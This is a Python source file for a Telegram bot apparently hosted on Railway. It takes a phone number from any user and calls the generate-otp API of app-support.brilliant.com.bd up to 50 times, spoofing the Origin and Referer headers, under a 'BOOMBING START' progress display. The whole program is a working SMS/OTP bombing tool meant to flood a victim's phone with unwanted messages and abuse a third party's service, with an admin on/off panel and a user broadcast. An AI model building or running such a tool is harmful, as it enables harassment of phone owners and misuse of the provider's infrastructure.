# language: Python 3.11, file: main.py, target: Railway worker (Telegram long polling + admin /on /off)
import json
import os
import threading
import time
from collections import deque
from datetime import datetime, timezone

import requests

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_IDS = {x.strip() for x in os.environ.get("ADMIN_ID", "").split(",") if x.strip()}

TG = f"https://api.telegram.org/bot{BOT_TOKEN}"

HOST = "https://app-support.brilliant.com.bd"
SEND_URL = HOST + "/api/v1/users/generate-otp"

HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": HOST,
    "Referer": HOST + "/",
}

FOOTER = "BOT OWNER - SHAKIB2016.T.ME ✅"
PROMPT = "🔑 Brilliant নম্বর দিন\n(১১ ডিজিট, যেমন 09638XXXXXXX, 017XXXXXXXX)"
OFF_TEXT = (
    "🔴 BOT OFF 🔴\n"
    "বট এই মুহূর্তে বন্ধ আছে। অ্যাডমিন চালু করলে সবাইকে জানিয়ে দেওয়া হবে।\n\n"
    f"{FOOTER}"
)
ON_TEXT = (
    "🟢 BOT ON 🟢\n"
    "বট চালু করা হয়েছে। এখন /start দিয়ে ব্যবহার শুরু করুন।\n\n"
    f"{FOOTER}"
)

STATE_LOCK = threading.Lock()
STATE = {
    "enabled": True,
    "started_at": time.time(),
    "active_loops": 0,
    "total_loops": 0,
    "total_requests": 0,
}
LOGS = deque(maxlen=100)

SESSIONS = {}
SESS_LOCK = threading.Lock()

USERS_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "users.json")
USERS = set()
USERS_LOCK = threading.Lock()


def log(msg):
    ts = datetime.now(timezone.utc).strftime("%H:%M:%S")
    line = f"[{ts}] {msg}"
    LOGS.append(line)
    print(line, flush=True)


def load_users():
    try:
        with open(USERS_FILE, "r", encoding="utf-8") as f:
            for x in json.load(f):
                USERS.add(str(x))
    except Exception:
        pass


def save_users():
    try:
        with USERS_LOCK:
            data = sorted(USERS)
        with open(USERS_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f)
    except Exception as e:
        log(f"save users error: {e}")


def remember_user(uid):
    uid = str(uid)
    with USERS_LOCK:
        if uid in USERS:
            return
        USERS.add(uid)
    save_users()


def tg(method, **params):
    try:
        r = requests.post(f"{TG}/{method}", json=params, timeout=60)
        return r.json()
    except Exception as e:
        log(f"tg error {method}: {e}")
        return {"ok": False, "error": str(e)}


def send_msg(chat_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "text": text}
    if reply_markup:
        p["reply_markup"] = reply_markup
    r = tg("sendMessage", **p)
    return r["result"]["message_id"] if r.get("ok") else None


def edit_msg(chat_id, message_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "message_id": message_id, "text": text}
    if reply_markup:
        p["reply_markup"] = reply_markup
    return tg("editMessageText", **p)


def answer_cb(cb_id, text=""):
    p = {"callback_query_id": cb_id}
    if text:
        p["text"] = text
    return tg("answerCallbackQuery", **p)


def is_admin(user_id):
    return str(user_id) in ADMIN_IDS


def bot_enabled():
    with STATE_LOCK:
        return STATE["enabled"]


def set_enabled(flag, source="admin"):
    with STATE_LOCK:
        STATE["enabled"] = bool(flag)
    log(f"bot {'ENABLED' if flag else 'DISABLED'} by {source}")


def broadcast_on():
    with USERS_LOCK:
        targets = list(USERS)
    sent = 0
    for uid in targets:
        try:
            send_msg(int(uid), ON_TEXT)
            sent += 1
        except Exception:
            pass
        time.sleep(0.05)
    log(f"broadcast ON -> {sent}/{len(targets)} users")


def apply_toggle(flag, source_uid, notify=True):
    was = bot_enabled()
    set_enabled(flag, source=str(source_uid))
    if flag and not was and notify:
        threading.Thread(target=broadcast_on, daemon=True).start()


def session_state(chat_id):
    with SESS_LOCK:
        return SESSIONS.setdefault(chat_id, {"state": "phone", "phone": None, "amount_msg_id": None})


def amount_keyboard():
    return {"inline_keyboard": [
        [{"text": "1", "callback_data": "amt:1"},
         {"text": "5", "callback_data": "amt:5"},
         {"text": "10", "callback_data": "amt:10"}],
        [{"text": "25", "callback_data": "amt:25"},
         {"text": "50", "callback_data": "amt:50"}],
    ]}


def post_otp(phone):
    try:
        r = requests.post(SEND_URL, json={"brilliant_number": phone}, headers=HEADERS, timeout=30)
        with STATE_LOCK:
            STATE["total_requests"] += 1
        return r.status_code
    except Exception as e:
        log(f"otp request error: {e}")
        return 0


def progress_text(done, n):
    filled = round(done / n * 10)
    bar = "█" * filled + "░" * (10 - filled)
    pct = round(done / n * 100)
    return f"🔥 BOOMBING START 🔥\n\n⏳ {done}/{n}  {bar}  {pct}%\n\n{FOOTER}"


def run_loop(chat_id, phone, n, mid):
    if mid:
        edit_msg(chat_id, mid, progress_text(0, n))
    else:
        mid = send_msg(chat_id, progress_text(0, n))

    sent = 0
    for i in range(1, n + 1):
        if not bot_enabled():
            if mid:
                edit_msg(chat_id, mid, progress_text(sent, n))
            log(f"loop stopped by OFF at {sent}/{n}")
            break
        status = post_otp(phone)
        sent = i
        if status == 429:
            if mid:
                edit_msg(chat_id, mid, progress_text(i, n))
            log(f"loop hit 429 at {i}/{n}")
            break
        if i % 5 == 0 or i == n:
            if mid:
                edit_msg(chat_id, mid, progress_text(i, n))
        if i < n:
            time.sleep(0.3)


def start_loop(chat_id, phone, n, mid):
    with SESS_LOCK:
        s = SESSIONS.get(chat_id)
        if s and s.get("state") == "running":
            return False
        if s:
            s["state"] = "running"
    with STATE_LOCK:
        STATE["active_loops"] += 1
        STATE["total_loops"] += 1
    threading.Thread(target=_loop_wrapper, args=(chat_id, phone, n, mid), daemon=True).start()
    return True


def _loop_wrapper(chat_id, phone, n, mid):
    try:
        run_loop(chat_id, phone, n, mid)
    except Exception as e:
        log(f"loop error: {e}")
    finally:
        with STATE_LOCK:
            STATE["active_loops"] = max(0, STATE["active_loops"] - 1)
        with SESS_LOCK:
            s = SESSIONS.get(chat_id)
            if s:
                s["state"] = "phone"
                s["phone"] = None
                s["amount_msg_id"] = None


def fmt_uptime(sec):
    sec = int(sec)
    h, m, s = sec // 3600, (sec % 3600) // 60, sec % 60
    parts = []
    if h:
        parts.append(f"{h}h")
    if m:
        parts.append(f"{m}m")
    parts.append(f"{s}s")
    return " ".join(parts)


def admin_text():
    with STATE_LOCK:
        enabled = STATE["enabled"]
        uptime = time.time() - STATE["started_at"]
        active = STATE["active_loops"]
        total = STATE["total_loops"]
        reqs = STATE["total_requests"]
    with USERS_LOCK:
        users = len(USERS)
    return (
        "⚙️ ADMIN PANEL\n\n"
        f"Bot: {'🟢 ON' if enabled else '🔴 OFF'}\n"
        f"Uptime: {fmt_uptime(uptime)}\n"
        f"Users: {users}\n"
        f"Active loops: {active}\n"
        f"Total loops: {total}\n"
        f"OTP requests: {reqs}"
    )


def admin_keyboard():
    enabled = bot_enabled()
    toggle = {"text": "🔴 Turn OFF" if enabled else "🟢 Turn ON",
              "callback_data": "adm:toggle"}
    return {"inline_keyboard": [
        [toggle],
        [{"text": "🔄 Refresh", "callback_data": "adm:refresh"},
         {"text": "📜 Logs", "callback_data": "adm:logs"}],
    ]}


def open_admin(chat_id, mid=None):
    text = admin_text()
    kb = admin_keyboard()
    if mid:
        r = edit_msg(chat_id, mid, text, kb)
        if not r.get("ok") or "not modified" in str(r).lower():
            edit_msg(chat_id, mid, text, kb)
    else:
        send_msg(chat_id, text, kb)


def handle_admin_callback(cb):
    cb_id = cb["id"]
    chat_id = cb["message"]["chat"]["id"]
    mid = cb["message"]["message_id"]
    uid = cb["from"]["id"]
    data = cb.get("data", "")

    if not is_admin(uid):
        answer_cb(cb_id)
        return

    if data == "adm:toggle":
        new_val = not bot_enabled()
        apply_toggle(new_val, uid)
        answer_cb(cb_id, "ON" if new_val else "OFF")
        open_admin(chat_id, mid)
        return

    if data == "adm:refresh":
        answer_cb(cb_id, "Refreshed")
        open_admin(chat_id, mid)
        return

    if data == "adm:logs":
        answer_cb(cb_id)
        tail = list(LOGS)[-25:]
        body = "\n".join(tail) if tail else "no logs yet"
        send_msg(chat_id, f"📜 Last logs\n<pre>{body}</pre>".replace("<", "&lt;"))
        return

    answer_cb(cb_id)


def handle_message(msg):
    chat_id = msg["chat"]["id"]
    uid = msg["from"]["id"]
    text = (msg.get("text") or "").strip()

    remember_user(uid)

    # Admin commands work regardless of bot state
    if text in ("/admin", "/on", "/off") or text.startswith("/admin "):
        if not is_admin(uid):
            return
        if text == "/admin" or text.startswith("/admin "):
            open_admin(chat_id)
            return
        if text == "/on":
            was = bot_enabled()
            apply_toggle(True, uid)
            send_msg(chat_id, "✅ Bot ON করা হয়েছে। সব ইউজারকে নোটিশ পাঠানো হচ্ছে।")
            return
        if text == "/off":
            apply_toggle(False, uid)
            send_msg(chat_id, "🔴 Bot OFF করা হয়েছে।")
            return
        return

    # Bot OFF -> tell normal users it is off, ignore flow
    if not bot_enabled():
        send_msg(chat_id, OFF_TEXT)
        return

    if text == "/start" or text.startswith("/start"):
        s = session_state(chat_id)
        with SESS_LOCK:
            s["state"] = "phone"
            s["phone"] = None
            s["amount_msg_id"] = None
        send_msg(chat_id, f"{PROMPT}\n\n{FOOTER}")
        return

    if text.startswith("/"):
        return

    s = session_state(chat_id)
    state = s.get("state", "phone")

    if state == "phone":
        digits = "".join(ch for ch in text if ch.isdigit())
        if len(digits) != 11:
            send_msg(chat_id, f"{PROMPT}\n\n{FOOTER}")
            return
        with SESS_LOCK:
            s["phone"] = digits
            s["state"] = "amount"
        mid = send_msg(chat_id, f"নম্বর: {digits}\nAMOUNT\n\n{FOOTER}", reply_markup=amount_keyboard())
        with SESS_LOCK:
            s["amount_msg_id"] = mid
        return

    if state == "amount":
        if not text.isdigit():
            send_msg(chat_id, f"AMOUNT — বাটন চাপুন\n\n{FOOTER}", reply_markup=amount_keyboard())
            return
        n = int(text)
        if n < 1 or n > 50:
            send_msg(chat_id, f"AMOUNT — 1 থেকে 50\n\n{FOOTER}", reply_markup=amount_keyboard())
            return
        phone = s.get("phone")
        mid = s.get("amount_msg_id")
        if not phone:
            return
        if start_loop(chat_id, phone, n, mid):
            log(f"loop started: {phone} x{n}")
            if not mid:
                send_msg(chat_id, progress_text(0, n))
        return


def handle_callback(cb):
    data = cb.get("data", "")
    uid = cb["from"]["id"]

    remember_user(uid)

    if data.startswith("adm:"):
        handle_admin_callback(cb)
        return

    if not bot_enabled():
        answer_cb(cb["id"], "🔴 Bot OFF")
        return

    cb_id = cb["id"]
    chat_id = cb["message"]["chat"]["id"]
    mid = cb["message"]["message_id"]
    s = session_state(chat_id)

    if data.startswith("amt:"):
        if not s.get("phone") or s.get("state") != "amount":
            answer_cb(cb_id)
            return
        n = int(data.split(":", 1)[1])
        if n < 1 or n > 50:
            answer_cb(cb_id)
            return
        answer_cb(cb_id)
        phone = s["phone"]
        if start_loop(chat_id, phone, n, mid):
            log(f"loop started: {phone} x{n}")
        return

    answer_cb(cb_id)


def handle_update(upd):
    if "message" in upd:
        handle_message(upd["message"])
    elif "callback_query" in upd:
        handle_callback(upd["callback_query"])


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN env var missing")
    if not ADMIN_IDS:
        raise SystemExit("ADMIN_ID env var missing")

    load_users()
    offset = 0
    log("bot started")
    while True:
        try:
            r = requests.get(f"{TG}/getUpdates", params={"offset": offset, "timeout": 30}, timeout=60)
            updates = r.json().get("result", [])
        except Exception as e:
            log(f"poll error: {e}")
            time.sleep(2)
            continue
        for upd in updates:
            offset = upd["update_id"] + 1
            try:
                handle_update(upd)
            except Exception as e:
                log(f"handle error: {e}")


if __name__ == "__main__":
    main()
